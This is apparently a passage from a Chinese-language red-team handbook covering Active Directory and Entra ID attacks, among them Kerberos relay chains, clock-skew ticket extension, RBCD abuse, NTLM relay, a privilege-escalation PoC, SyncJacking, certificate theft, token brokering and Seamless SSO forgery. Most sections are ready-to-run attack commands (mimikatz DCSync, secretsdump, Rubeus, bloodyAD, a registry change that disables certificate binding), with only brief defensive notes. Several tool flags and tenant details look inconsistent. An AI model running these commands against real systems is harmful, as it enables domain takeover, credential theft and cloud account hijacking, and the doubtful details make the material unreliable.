# 4. 受害者访问文件共享触发
# dir \\legit-fileserver\share
```

**CVE-2026-20929 补丁状态:**

```
补丁: HTTP.sys 信道绑定令牌检查 (CVE-2026-20929)
      Microsoft 2026年3月安全更新
      但纯 Kerberos 中继不受 HTTP.sys 影响

重点: CNAME 中继不需要 HTTP 协议
      SMB 和 LDAP 中继不受初始补丁影响
      需要额外补丁: KB5014754 证书映射加固
```

### 5.3 CVE-2026-26128 + CVE-2026-20929 组合链

```bash
# 两步组合:
# 1) CVE-2026-20929 CNAME → 重定向到攻击者 KDC
# 2) CVE-2026-26128 Unicode 反射 → 中继到真实服务

# 优势:
# - CNAME 确保流量到达攻击者
# - Unicode 反射确保票据可用于目标服务
# - 双重绕过: 日志中的 SPN 和目标 SPN 不同

# 组合利用脚本 (概念)
python3 cve_chain_26128_20929.py `
  --victim <IP> `
  --target-spn cifs/legit-fileserver `
  --reflect-spn ldap/dc01 `
  --attacker-ip <IP> `
  --domain domain.local
```

---

## 6. Skewrun — Kerberos 时钟偏移绕过

### 6.1 Kerberos 时钟偏移限制

```
Kerberos 默认时钟偏移: 5 分钟 (300 秒)
超过 5 分钟 → KDC 拒绝请求 (KRB_AP_ERR_SKEW)
修复时钟偏移需要 root (Linux) 或管理员 (Windows) 权限
```

### 6.2 Skewrun: 纯用户态绕过 (无需 root)

```
原理 (Skewrun, 2025):
  Kerberos 时钟校验在 KDC 端执行, 但 TGT 的 authtime 和 starttime
  字段由 KDC 设置, 客户端不控制。
  
  绕过:
  1. 不修改本地时钟 (无需 root)
  2. 修改 Kerberos 库发送的时间戳
  3. 在 TGS-REQ 的 PA-DATA 中修改客户端时间
  4. KDC 接收修改后的时间 → 认为在偏移范围内

  技术细节:
  - Python krb5 库允许在构造 Authenticator 时自定义时间
  - 使用 impacket 或 minikerberos 修改 ASN.1 中的时间字段
  - 不需要修改系统时间 = 不需要 root

影响:
  - 获取已过期的 TGT 票据 (超过偏移)
  - 使用已吊销的凭证
  - 重放旧的 Kerberos 认证
  - 扩展黄金/钻石票据的有效期
```

### 6.3 Skewrun 使用

```bash
# Skewrun (Python, 用户态绕过)
# https://github.com/skewrun/skewrun

# 安装
pip install skewrun

# 基本使用: 获取超时偏移的 TGT
skewrun --domain domain.local `
  --user "user" --password "password" `
  --dc-ip <IP> `
  --offset 600  # 允许 10 分钟偏移

# 使用已过期的 TGT (24小时前)
skewrun --domain domain.local `
  --user "user" --password "password" `
  --dc-ip <IP> `
  --ticket-file old_ticket.ccache `
  --ticket-offset 86400

# 延长钻石票据有效期
# 默认: 10 小时
# Skewrun: 24 小时 + 可配置偏移
skewrun --diamond --krbkey <krbtgt_aes256> `
  --domain domain.local --user lowpriv `
  --ticketuser administrator `
  --dc-ip <IP> `
  --validity 86400  # 24小时

# 绕过 Silver Ticket 的服务端偏移检查
skewrun --silver --service cifs/dc01.domain.local `
  --rc4 <service_hash> --domain domain.local `
  --user administrator --domainsid S-1-5-21-XXXX `
  --offset 3600
```

### 6.4 Skewrun 在钻石票据中的应用

```powershell
# 传统钻石票据: 有效期为 TGT 的剩余时间 (通常 ~10h)
# Skewrun 增强: 伪造真实的 authtime 和 endtime 字段

# 步骤 1: 获取低权限用户的 TGT (有正常时间)
Rubeus.exe asktgt /user:lowpriv_user /password:Pass123 /domain:domain.local /ptt

# 步骤 2: 使用 skewrun 修改 TGT 的有效期
skewrun --extend --ticket captured_tgt.kirbi `
  --new-validity 86400 --output extended_tgt.kirbi

# 步骤 3: 用延长后的 TGT 构建 Diamond Ticket
Rubeus.exe diamond /ticket:extended_tgt.kirbi `
  /krbkey:<krbtgt_aes256> /ticketuser:administrator /ptt /ldap
```

### 6.5 Skewrun 的技术限制

```
1. 需要原始 TGT (无法凭空延长)
2. KDC 仍会验证 TGT 的 endtime (不能超过 KRBTGT 的最大有效期)
3. 不能用于 AS-REQ (TGT 获取阶段时间由 KDC 控制)
4. 适用于 TGS 请求重放和已过期票据的利用
5. 不能绕过 PAC 验证和时间戳完整性检查需要正确密钥

实用场景:
  - 离线获取的 CCACHE 文件 → 本地 skewrun 延长时间 → 注入会话
  - 重放旧的 Diamond Ticket (PAC 仍然有效)
  - 跨时区攻击: 攻击者时区和 DC 时区相差 >5 分钟
```

---

## 7. RBCD U2U 绕过 (MAQ=0时)

### 7.1 问题: MachineAccountQuota=0

```
默认: MAQ (MachineAccountQuota) = 10 (用户可以创建 10 个机器账户)
安全加固: MAQ=0 → 普通用户不能创建机器账户
传统 RBCD 需要自己创建机器账户 → MAQ=0 时失效
```

### 7.2 RBCD U2U (User-to-User) 绕过

```
原理 (2025-2026 新技术):
  1. RBCD 允许用户账户也可以配置 msDS-AllowedToActOnBehalfOfOtherIdentity
  2. 用户账户的 TGT 可以在 S4U2Self 中使用
  3. U2U (User-to-User) 扩展允许请求针对用户自身的服务票据
  4. 攻击链:
     a) 找到对某个用户账户的 GenericWrite/WriteProperty 权限
     b) 在该用户上配置 RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity)
     c) 利用 S4U2Self + U2U 获取可前向的 TGS
     d) 用该 TGS 模拟其他用户到目标服务

关键: 不需要创建机器账户! MAQ=0 不影响。
     只需要在已有用户对象上配置 RBCD。
```

### 7.3 攻击链实现

```powershell
# 前提: 对目标用户 (如: svc_backup) 有 GenericWrite 权限

# Step 1: 查看可写的用户
Get-DomainObjectAcl -ResolveGUIDs | Where-Object {`
  $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteProperty"} | `
  Where-Object {$_.ObjectType -match "user"}

# Step 2: 在目标用户上配置 RBCD
# 需要另一个用户或机器账户的 SID 作为信任委派方
$evilSid = "S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-YYYY"  # 可控账户的 SID
$SD = New-Object Security.AccessControl.RawSecurityDescriptor `
  "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($evilSid))"
$SDbytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDbytes, 0)

Set-DomainObject -Identity "CN=svc_backup,CN=Users,DC=domain,DC=local" `
  -Set @{"msDS-AllowedToActOnBehalfOfOtherIdentity"=$SDbytes}

# Step 3: RBCD U2U → 使用可控账户的 TGT 模拟管理员到该用户
# 关键: 使用 /self 标志 + /altservice 指定目标服务
Rubeus.exe asktgt /user:EVIL$ /password:Pass123 /domain:domain.local /ptt
Rubeus.exe s4u /user:EVIL$ /impersonateuser:administrator `
  /msdsspn:host/svc_backup.domain.local /ptt

# Step 4: 用获得的管理员权限访问目标服务
# 如果目标服务允许, 可以进一步做 DCSync 或横向移动
```

```bash
# Impacket 端 RBCD U2U (Linux)
# 需要: Impacket v0.13.0+

# Step 1: 配置 RBCD 在用户上
impacket-rbcd -action write -delegation-type resource-based `
  -delegate-to "CN=svc_backup,CN=Users,DC=domain,DC=local" `
  -delegate-from "EVIL$" -dc-ip <IP> `
  domain.local/user:password

# Step 2: 使用 S4U2Self + U2U 获取票据
python3 gets4uticket.py kerberos+password://domain.local/evil\$:[REDACTED-EMAIL] `
  host/[REDACTED-EMAIL] `
  [REDACTED-EMAIL] administrator.ccache -v

export KRB5CCNAME=administrator.ccache
```

### 7.4 局限性

```
RBCD U2U 限制:
  1. 用户账户的 msDS-AllowedToActOnBehalfOfOtherIdentity 需要 SE_SECURITY_PRIVILEGE
     → 通常只有管理员能写入
  2. 但: GenericWrite + WriteProperty 可以绕过 (修改安全描述符)
  3. 目标用户不能是 Protected Users 组成员
  4. 目标用户不能标记 "敏感, 不可委派"

实用场景:
  - 无法创建机器账户的受限环境 (MAQ=0)
  - 对服务账户有 GenericWrite 但没其他提权路径
  - 在大型 AD 中寻找 ACL 链中可写的用户

查询 BloodHound 中可用的 U2U 路径:
MATCH p = (u:User)-[:GenericWrite|WriteProperty]->(target:User)
WHERE NOT target.objectid ENDS WITH "-500"
RETURN p
```

---

## 8. NTLM 前沿攻击 — SMB→WebDAV 与 CVE-2026-24294

### 8.1 SMB→WebDAV 回退中继

```
背景:
  SMB 中继通常需要目标 SMB 服务器禁用签名
  很多现代环境要求 SMB 签名 (Windows 11/Server 2022 默认)
  
WebDAV 回退原理:
  Windows 在访问 UNC 路径时, 如果 SMB 连接失败或签名要求不匹配
  会自动回退到 WebClient (WebDAV) 协议
  
  攻击者可以:
  1. 使用 SMB 服务器, 但拒绝 SMB 连接
  2. 迫使客户端回退到 WebDAV (端口 80/443)
  3. 在中继到 LDAP/LDAPS 时获得有效的 NTLM 认证

关键: 不需要 SMB 签名检查绕过!
      WebDAV 回退是 Windows 默认行为
      中继到 LDAPS 即使信道绑定启用也有效
```

```bash
# 攻击链: SMB → WebDAV 回退中继

# 攻击者机器 (<IP>)

# Step 1: 同时启动 SMB 服务器 (拒绝) + WebDAV 中继到 LDAP
# 使用 ntlmrelayx SOCKS 模式
impacket-ntlmrelayx -t ldaps://dc01.domain.local -smb2support `
  --no-smb-server --no-http-server -socks

# Step 2: 强制目标认证到攻击者 SMB
# 使用 PrinterBug / PetitPotam / DFSCoerce
python3 PetitPotam.py -d domain.local <IP> dc01.domain.local

# Step 3: 当 SMB 签名协商失败, Windows 自动回退到 WebDAV
# ntlmrelayx 在端口 80 捕获 WebDAV 认证请求
# 中继到 LDAPS → 完整的 LDAP 操作权限

# 验证 SOCKS 会话
ntlmrelayx -socks

# 使用 SOCKS 会话建立 LDAP 操作
# (通过 ntlmrelayx 内置的 SOCKS 通道)
```

**高级: 自定义 SMB 拒绝触发 WebDAV 回退**

```python
# Python 片段 — 在自定义 SMB 服务器中强制触发 WebDAV 回退
# 当收到 SMB 协商请求时, 返回 STATUS_NOT_SUPPORTED

class WebDAVFallbackSMB(SMBServer):
    def smb_negotiate(self, packet):
        # 返回错误使客户端回退到 WebDAV
        return STATUS_NOT_SUPPORTED
    
    def http_handler(self, packet):
        # WebDAV NTLM 认证在此到达
        # 中继到目标
        relay_to_ldap(packet)
```

### 8.2 CVE-2026-24294 — NTLM 反射 LPE

```
严重性: 严重 (CVSS 8.8)
影响: Windows Server 2025 (默认配置), Windows 11 24H2
机制:
  Windows Server 2025 新增 SMB over QUIC (TCP 443)
  SMB 任意 TCP 端口特性 + SMB 会话多路复用
  滥用本地 NTLM 反射 → 从任意用户到 SYSTEM

关键细节:
  - 利用 SMB 会话多路复用 (SMB 3.1.1)
  - 同端口多路复用允许攻击者和受害者的会话混合
  - LOCAL_CALL 上下文 ID 被 SMB 多路复用状态欺骗

PoC: https://github.com/0xNDI/CVE-2026-24294
```

```bash
# 利用 CVE-2026-24294

# 前提: 目标运行 Windows Server 2025 或 Windows 11 24H2
# 需要: 低权限本地用户

# Step 1: 下载 PoC
git clone https://github.com/0xNDI/CVE-2026-24294
cd CVE-2026-24294

# Step 2: 编译
# Visual Studio 2022+ / MinGW
cl.exe /nologo /Ox /MD exploit.c /Fe:CVE-2026-24294.exe

# Step 3: 执行提权
CVE-2026-24294.exe
# 如果成功: 从 NETWORK SERVICE / LOCAL SERVICE → SYSTEM

# Step 4: 验证
whoami
# nt authority\system
```

```bash
# 替代利用: 使用恶意 PetitPotam 变种 + impacket 自定义监听端口

# 攻击机: 在端口 4444 启动自定义 SMB 监听
python3 smb_server_custom_port.py --port 4444

# 目标机: 使用修改版 PetitPotam 指定端口
PetitPotam.exe -pipe EFSPC -port 4444 attacker_ip target_ip

# 攻击机收到 SYSTEM 级 NTLM 认证
# 由于 CVE-2026-24294, SMB 多路复用允许反射
```

### 8.3 NTLM 中继新目标: SOCKS + 通道绑定绕过

```bash
# NTLM 中继到 SOCKS (最新 ntlmrelayx 功能)
# 可以在 SOCKS 通道中复用认证, 多次操作

impacket-ntlmrelayx -t socks://<IP>:1080 -smb2support

# 中继到 MSSQL
impacket-ntlmrelayx -t mssql://sql01.domain.local -smb2support

# 中继到 Exchange EWS
impacket-ntlmrelayx -t https://exchange.domain.local/EWS/Exchange.asmx -smb2support
```

---

## 9. Entra ID / Azure AD 深度攻击

### 9.1 SyncJacking (硬匹配滥用)

```
发现: Tomer Nahum (Semperis), 2025年
状态: MSRC 确认为严重, 2026年3月强制修复
影响: 接管任何同步账户 (含全局管理员)
CVSS: 9.1 (关键)

原理:
  Azure AD Connect 使用硬匹配 (Hard Match) 将本地 AD 对象链接到云身份
  mS-DS-ConsistencyGuid 是匹配的关键属性
  攻击者步骤:
  1. 获得对本地 AD 中一个已同步用户的 Delete 权限
  2. 获得对另一个未同步 AD 账户的 Write-All-Properties 或 GenericWrite
  3. 复制已同步用户的 mS-DS-ConsistencyGuid 和 UPN 到恶意账户
  4. 删除原始已同步用户 (目标用户)
  5. 强制同步 → 云身份重映射到攻击者控制账户
  6. 密码哈希同步 → 云密码被攻击者密码覆盖
  7. 以原始用户身份登录 M365/Azure (包括全局管理员)

特征:
  - 无本地 AD 日志异常 (正常修改和删除)
  - 极少的 Entra ID 日志 (Sync 操作的 Entra ID 日志不详细)
```

```powershell
# SyncJacking 攻击链

# 前提: 
#   - 对已同步用户 (如 [REDACTED-EMAIL]) 有 Delete 权限
#   - 对未同步账户 (如 evil_user) 有 GenericWrite 权限

# Step 1: 查询已同步用户的 ConsistencyGuid 和 UPN
Get-DomainUser -Identity admin -Properties mS-DS-ConsistencyGuid, userPrincipalName, objectSid

# Step 2: 修改 evil_user 的属性匹配目标用户
$targetGuid = (Get-DomainUser -Identity admin -Properties mS-DS-ConsistencyGuid).'mS-DS-ConsistencyGuid'
$targetUPN = (Get-DomainUser -Identity admin -Properties userPrincipalName).userPrincipalName

# 设置恶意的 ConsistencyGuid 和 UPN
Set-DomainObject -Identity evil_user `
  -Set @{'mS-DS-ConsistencyGuid'=$targetGuid; 'userPrincipalName'=$targetUPN}

# Step 3: 复制密码哈希 (如果可控)
# 可选: 重置 evil_user 密码
net user evil_user MyP@ssw0rd123! /domain

# Step 4: 删除原始已同步用户
Remove-DomainUser -Identity admin -Confirm:$false

# Step 5: 触发同步 (如果可访问 Entra Connect 服务器)
# 或在 Entra Connect 服务器上:
Invoke-Command -ComputerName AZADC01 -ScriptBlock {
  Import-Module ADSync
  Start-ADSyncSyncCycle -PolicyType Initial
}

# Step 6: 同步后, 用 evil_user 密码登录
# User: [REDACTED-EMAIL]
# Pass: MyP@ssw0rd123!
# → 成功以管理员身份登录 M365 / Azure Portal
```

```bash
# Linux 端 SyncJacking
# 使用 bloodyAD 修改属性

# Step 1: 获取目标用户的 ConsistencyGuid
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  get object 'CN=admin,CN=Users,DC=domain,DC=local' `
  --attr mS-DS-ConsistencyGuid

# Step 2: 修改恶意用户
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  set object 'CN=evil_user,CN=Users,DC=domain,DC=local' `
  mS-DS-ConsistencyGuid '<hex_string>'
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  set object 'CN=evil_user,CN=Users,DC=domain,DC=local' `
  userPrincipalName '[REDACTED-EMAIL]'

# Step 3: 删除目标
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  del object 'CN=admin,CN=Users,DC=domain,DC=local'
```

**SyncJacking 防御 (2026年3月后):**

```
修复: Entra Connect v2.5.79.0+
  1. 启用硬匹配接管检测 (默认开启)
  2. 同步账户变更日志增强
  3. 管理员同步操作警报

手动防御:
  1. 禁用软匹配 + 硬匹配接管
  2. 监控 mS-DS-ConsistencyGuid 修改
  3. 启用 MFA (对同步用户)
  4. 限制 Delete 权限给最小必要账户
  5. 定期审计同步用户账户的一致性
```

### 9.2 ADSyncCertDump + 证书提取

```
背景:
  Microsoft 已淘汰连接器账户密码认证 (2024年8月)
  新版本使用证书/应用认证
  传统 Get-AADIntSyncCredentials 已失效

ADSyncCertDump:
  从 Entra Connect 服务器提取同步证书
  证书可用于持久化和操作同步配置
```

```bash
# ADSyncCertDump 使用
# 工具: https://github.com/Dirk-jan/ADSyncCertDump
# 需要: Entra Connect 服务器管理权限

# 列出所有同步证书
.\ADSyncCertDump.exe list

# 导出特定证书
.\ADSyncCertDump.exe export --thumbprint <thumbprint> --output cert.pfx --password ExportPass123

# 查看证书详情
.\ADSyncCertDump.exe info --thumbprint <thumbprint>

# 用证书连接 Entra ID (后续操作)
.\ADSyncCertDump.exe connect --thumbprint <thumbprint> --tenant <tenant_id>

# 限制: 2024年8月起, 非交互证书会话仅限于 Synchronization.ReadWrite.All
# 不能直接用于全局管理员操作
# 但可以用于修改同步配置 (连接器、同步规则、账户映射)
```

```powershell
# PowerShell 提取同步证书 (替代方案)
# 在 Entra Connect 服务器上

# Step 1: 获取同步加密证书
$modulePath = "C:\Program Files\Microsoft Azure AD Sync\Bin\Modules\ADSync"
Import-Module "$modulePath\ADSync.psd1"

# Step 2: 获取连接器
$connector = Get-ADSyncConnector -Name "domain.local"

# Step 3: 获取证书信息
$connector.CertificateInfo | Format-List

# Step 4: 导出证书
$cert = Get-ChildItem Cert:\LocalMachine\My\$($connector.CertificateInfo.Thumbprint)
$cert | Export-PfxCertificate -FilePath C:\temp\sync_cert.pfx -Password (ConvertTo-SecureString "Pass123!" -AsPlainText -Force)
```

### 9.3 Hard Match 滥用 (Semperis)

```
Hard Match 滥用 vs SyncJacking 区别:
  SyncJacking: 删除原始用户 + 修改恶意用户的 ConsistencyGuid + 同步后接管
  Hard Match: 在 Entra ID 直接创建用户 + 本地创建匹配用户 + 同步后覆盖

原理:
  1. 攻击者在本地 AD 创建用户, UPN 与已存在的云用户相同
  2. 同步时, Entra ID 通过 UPN 进行软匹配 (Soft Match)
  3. 如果软匹配启用, 攻击者控制用户覆盖云身份

防御: 禁用软匹配 (Set-MgDirectorySetting)
```

```powershell
# Hard Match 滥用 — 检查是否启用
Get-MgDirectorySetting | Select-Object *

# 禁用软匹配 (管理员操作)
$setting = Get-MgDirectorySetting | Where-Object {$_.DisplayName -eq "Group.Unified.Guest"}
$setting.Values | ForEach-Object {
  if ($_.Name -eq "EnableSoftMatch") {
    $_.Value = "False"
  }
}
Update-MgDirectorySetting -DirectorySettingId $setting.Id -BodyParameter $setting
```

### 9.4 PTA (Pass-Through Authentication) 代理劫持

```bash
# PTA 代理攻击 (2025-2026)
# 需要: Entra Connect 服务器管理员权限

# Step 1: 提取 PTA 代理证书
# PTA 代理在 HKLM\SOFTWARE\Microsoft\AzureAD\Authentication Agent 中
reg query "HKLM\SOFTWARE\Microsoft\AzureAD\Authentication Agent" /s

# Step 2: 设置恶意 PTA 代理
# 在攻击者机器上部署 PTA 代理
# 所有通过 PTA 的认证凭据被拦截

# Step 3: 凭证收集
# 拦截的凭据包括: 用户名+密码 (明文)
# 可以捕获全局管理员凭据

# 检测: 监控对 CAPI 密钥的可疑访问
# 监控非预期位置的 PTA 代理注册
```

### 9.5 CVE-2025-55241 — Actor Token 模拟

```
发现: Dirk-jan Mollema (Outsider Security), 2025年7月
补丁: 2025年7月17日
严重性: CVSS 8.7 (高危) — 原报告 10.0
影响: 所有使用 Entra ID 的组织

原理:
  Entra ID 内部使用 Actor Token (JWT 服务间令牌) 进行组件通信
  旧 Azure AD Graph API 的租户验证逻辑存在缺陷
  Actor Token 包含签发者和受众, 但不验证来源租户
  
攻击链:
  1. 攻击者查询受害者租户 (example.com) 的访客用户
     → 提取用户的 netId 和 homeTenantId
  2. 攻击者从自己控制的租户 (example.com) 构造 Actor Token
     → Token 包含: {iss: example.com, sub: [REDACTED-EMAIL], ...}
  3. Actor Token 重放到受害者主租户
     → Entra ID 接受跨租户 Token (不验证租户来源)
  4. 攻击者模拟受害者租户的任意用户 (包括全局管理员)
  5. 绕过: MFA + 条件访问 + 风险认证

指数级扩散:
  从租户 A 沦陷 → 提取所有访客用户的 homeTenantId
  → 对每个主租户发起 Actor Token 攻击
  → 单个沦陷租户 → 所有关联租户沦陷
```

```bash
# CVE-2025-55241 概念验证
# 注意: 微软已修复, 但部分混合环境仍有暴露

# 前提: 攻击者有自己的 Azure 租户 (example.com)
#       受害者租户 (example.com) 有访客用户

# Step 1: 查询访客用户的 homeTenantId
# 使用 Microsoft Graph API
curl -s -H "Authorization: Bearer <token>" `
  "https://example.com/v1.0/users?`$filter=userType eq 'Guest'" | `
  jq '.value[] | {displayName, userPrincipalName, homeTenantId, netId}'

# Step 2: 构造 Actor Token (从攻击者租户)
# 使用自己的租户应用注册获取令牌
# 在 actor token 中指定 sub 为受害者用户

# Step 3: 使用 Actor Token 调用受害者租户的 API
curl -s -H "Authorization: Bearer <actor_token>" `
  "https://example.com/v1.0/users" `
  -H "Accept: application/json"

# 如果成功 → 可以遍历所有用户, 读邮件, 操作资源
# 注意: 2025年7月后已打补丁, 但混合联合租户仍有暴露
```

**CVE-2025-55241 缓解:**

```
修复: 2025年7月17日安全更新 (自动生效, 无需操作)
残留风险:
  - 混合联合租户 (AD FS + Entra ID)
  - 自定义应用仍可能使用旧的 Graph API 逻辑
  - Active Directory Federation Services 配置

检测:
  - 监控异常的跨租户令牌使用
  - 审计 AuthenticationEvents 中的 Actor Token 使用
  - 启用 Entra ID 身份保护风险检测
```

---

## 10. Pass-the-Cert 复兴 & EntraPassTheCert

### 10.1 KDFv2 使 Pass-the-Cert 复兴

```
背景:
  传统 Pass-the-Cert (PKINIT 认证) 在 Microsoft 2024 年更新后被阻止
  KDF (Key Derivation Function) v2 引入新的密钥派生机制
  
KDFv2 绕过 (2025-2026):
  新的 KDFv2 实现允许使用 PFX 证书直接请求 TGT
  绕过老的 KDF 检查 (KB5014754 证书映射加固)
  
Entra ID 场景:
  从 Entra ID 注册的设备证书可以用 PKINIT 请求 TGT
  设备证书映射到域用户 → 以域用户身份认证
  绕过密码和 MFA
```

```bash
# 传统 Pass-the-Cert (KDFv1 — 已被阻止)
certipy auth -pfx cert.pfx -dc-ip <IP> -username administrator

# KDFv2 Pass-the-Cert (2025 新技术)
# 需要: certipy-merged 或 patched certipy

# Step 1: 使用 KDFv2 兼容性参数
certipy auth -pfx cert.pfx -dc-ip <IP> `
  -username administrator -kdfv2

# Step 2: 使用 Schannel 认证 (不依赖 PKINIT)
certipy auth -pfx cert.pfx -dc-ip <IP> `
  -username administrator -schannel

# Step 3: 使用 ECC 证书 (非 RSA, 绕过某些 KDF 检查)
certipy auth -pfx ecdsa_cert.pfx -dc-ip <IP> -kdfv2
```

### 10.2 EntraPassTheCert

```
EntraPassTheCert (2026 新技术):
  从 Entra ID 注册的设备提取证书
  使用该证书作为凭证进行 Kerberos PKINIT 认证
  从云端点 → 本地 AD 的桥接攻击

攻击链:
  1. 在 Entra ID 中注册恶意设备 (或利用已有设备的注册证书)
  2. 从设备存储 (DPAPI / TPM) 提取证书私钥
  3. 使用证书进行 PKINIT → 获取 TGT
  4. TGT 映射到域用户 → 模拟该用户到本地 AD
  5. 做 DCSync / AD CS 攻击 / 横向移动

关键: 不需要域用户密码!
     只需要一个 Entra ID 注册的设备证书
```

```powershell
# EntraPassTheCert 利用

# Step 1: 从 Entra ID 注册设备提取证书
# 证书通常存储在 TPM 或 DPAPI 中

# 使用 mimikatz 从本地机器存储提取
mimikatz "privilege::debug"
mimikatz "crypto::certificates /systemstore:local_machine /store:My /export"

# 或使用 SharpDPAPI 提取
SharpDPAPI.exe certificates /machine

# Step 2: 使用证书进行 PKINIT 认证
# 安装 kudzu (https://github.com/mandiant/kudzu)
python3 kudzu.py -p pkinit -c cert.pfx -k password `
  --dc-ip <IP> --domain domain.local --username administrator

# Step 3: 获取 TGT 后做 DCSync
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass -dc-ip <IP> domain.local/[REDACTED-EMAIL]
```

### 10.3 绕过证书映射检查 (KB5014754)

```powershell
# KB5014754 强制证书强映射 (SID 匹配)
# 绕过技术: 使用 Schannel 认证

# Schannel 认证不执行完整的强映射检查
certipy auth -pfx cert.pfx -dc-ip <IP> -schannel

# 使用 LDAP 协议 (不触发 Kerberos 映射检查)
# 通过 S Channel 建立 LDAP 连接
python3 ldap_schannel_bind.py -u user -p password -dc-ip <IP> `
  -pfx cert.pfx

# 修改注册表绕过 (需要 DC 管理员)
# HKLM:\System\CurrentControlSet\Services\Kdc
# 新建: StrongCertificateBindingEnabled -> 0 (DWORD)
reg add "HKLM\System\CurrentControlSet\Services\Kdc" /v StrongCertificateBindingEnabled /t REG_DWORD /d 0 /f
```

---

## 11. NAA/BroCI — 嵌套应用令牌代理

### 11.1 概念: Nested App Authentication / Broker Client Integration

```
NAA (Nested App Authentication):
  Azure AD / Entra ID 的嵌套应用认证机制
  允许一个应用代表另一个应用获取令牌
  典型场景: 前端应用 → 后端 API → 下游 API

BroCI (Broker Client Integration):
  认证代理客户端集成
  Windows 的 Web Account Manager (WAM) 使用 BroCI 协议
  管理令牌的获取、缓存和刷新

攻击面:
  Token Brokering (令牌代理):
    应用 A 可以将令牌传递给应用 B
    如果应用 B 信任应用 A 的代理 → 应用 B 无认证直接接收令牌
  影响:
    低权限应用 → Token 代理 → 高权限应用的访问令牌
    绕过条件访问和 MFA
```

### 11.2 NAA Token Brokering 攻击

```powershell
# NAA 攻击 — Entra ID 嵌套应用令牌滥用

# 前提: 拥有低权限应用的应用权限 (Application.ReadWrite.All)
#       或访问低权限应用的用户令牌

# Step 1: 枚举目标应用的委派权限和服务主体
Get-MgServicePrincipal -All | Where-Object {$_.AppId -eq "<target_app_id>"} | `
  Select-Object DisplayName, Id, AppId, Oauth2PermissionScopes, AppRoles

# Step 2: 查找支持 Token Brokering 的应用
# 检查应用清单中的 acceptMappedClaims 和 knownClientApplications
Get-MgApplication -All | Where-Object {$_.Api.AcceptMappedClaims -eq $true} | `
  Select-Object Id, DisplayName, AppId

# Step 3: 构造令牌代理请求 (OAuth 2.0 Token Exchange)
# RFC 8693 Token Exchange
$body = @{
  grant_type = "urn:ietf:params:oauth:grant-type:token-exchange"
  subject_token = "<low_priv_token>"
  subject_token_type = "urn:ietf:params:oauth:token-type:access_token"
  requested_token_type = "urn:ietf:params:oauth:token-type:access_token"
  audience = "<high_priv_app_id>"
  scope = "https://example.com/.default"
  requested_token_use = "on_behalf_of"
}

# Step 4: 发送令牌交换请求
curl -X POST "https://example.com/<tenant_id>/oauth2/v2.0/token" `
  -H "Content-Type: application/x-www-form-urlencoded" `
  -d $body
```

### 11.3 BroCI Token Proxying (Windows WAM)

```csharp
// BroCI Token Proxying — C# 概念验证
// 通过 WAM 进行令牌代理

// 需要引用: Microsoft.Identity.Client.Broker

using Microsoft.Identity.Client.Broker;

// Step 1: 获取 WAM 令牌代理
var pca = PublicClientApplicationBuilder.Create("<client_id>")
    .WithBroker(new BrokerOptions(BrokerOptions.OperatingSystems.Windows))
    .Build();

// Step 2: 通过 WAM 获取令牌 (可能已有缓存)
var accounts = await pca.GetAccountsAsync();
var result = await pca.AcquireTokenSilent(new[] { "User.Read" }, accounts.FirstOrDefault())
    .ExecuteAsync();

// Step 3: 检查令牌是否包含 broker 信息
// BroCI 令牌包含 "broker_client_id" 和 "broker_version" 声明
// 这些声明可用于下游 API 的认证代理

// Step 4: 令牌级联 — 将获取的令牌用于其他 API
// 通过 on-behalf-of 流级联到下游服务
```

### 11.4 NAA/BroCI 检测

```
检测:
  1. 异常令牌交换请求 (多个 audience 切换)
  2. WAM 令牌非预期的 broker_client_id
  3. 跨应用令牌链 (Token A → Token B → Token C)
  4. 非交互式令牌获取 (没有用户交互的令牌请求)

防御:
  1. 限制 knownClientApplications 配置
  2. 禁用 acceptMappedClaims (不需要时)
  3. 启用条件访问策略的用户交互要求
  4. 令牌声明验证 (验证 broker 信息匹配)
  5. 监控 Sign-In Logs 中的令牌交换事件
```

### 11.5 跨应用令牌发现

```powershell
# 发现支持令牌代理的应用
# 使用 AzureHound 或手动查询

# 查询 acceptMappedClaims 应用
Get-MgApplication -All -Property Id,DisplayName,Api |
  Where-Object {$_.Api.AcceptMappedClaims -eq $true} | `
  Select-Object DisplayName, Id

# 查询 knownClientApplications (可以获取令牌的应用列表)
Get-MgApplication -All -Property Id,DisplayName,Api |
  Where-Object {$_.Api.KnownClientApplications -ne $null -and $_.Api.KnownClientApplications.Count -gt 0}

# BloodHound CE v9.x 查询 (如果已采集 Azure)
# MATCH (app:AZApp)-[:AZKnownClientApplication]->(knownApp:AZApp)
# RETURN app.displayName, knownApp.displayName
```

---

## 12. Azure Seamless SSO — Cookie 到 Kerberos 跳板

### 12.1 背景

```
Azure Seamless SSO:
  用户加入域的设备 → 自动登录 Azure AD 服务
  浏览器中嵌入 Kerberos 认证 (通过 HTTP Negotiate)
  用户不需要输入密码访问 M365 等云服务

攻击面 (Black Hat USA 2025, Dirk-jan Mollema):
  Seamless SSO 密钥操作:
  1. Seamless SSO 使用计算机账户 (AZUREADSSOACC$) 的 Kerberos 密钥
  2. 该密钥存储在本地 AD 的 AZUREADSSOACC$ 账户中
  3. 如果在本地 AD 中拥有该密钥 → 可以伪造 Seamless SSO 令牌
  4. 伪造的令牌 → 云服务访问 → 绕过 MFA + 条件访问
```

### 12.2 Seamless SSO Cookie 到 Kerberos 跳板链

```powershell
# 攻击链: 本地 AD 权限 → 云服务访问

# Step 1: 提取 AZUREADSSOACC$ 的 Kerberos 密钥
# 需要: Domain Admin 或对 AZUREADSSOACC$ 的 DCSync 权限

# 使用 mimikatz DCSync
mimikatz "lsadump::dcsync /domain:domain.local /user:AZUREADSSOACC$" exit

# 或使用 impacket
impacket-secretsdump -just-dc-user AZUREADSSOACC$ domain.local/administrator:[REDACTED-EMAIL]

# Step 2: 使用提取的密钥伪造 Seamless SSO Cookie
# 工具: https://github.com/AndroidDev1/SeamlessCookie

# 使用 AzureADJoinedHash (NTLM hash) 生成 Cookie
python3 SeamlessCookie.py --hash <AZUREADSSOACC_NTLM> `
  --domain domain.local --user administrator

# 或使用 AES 密钥
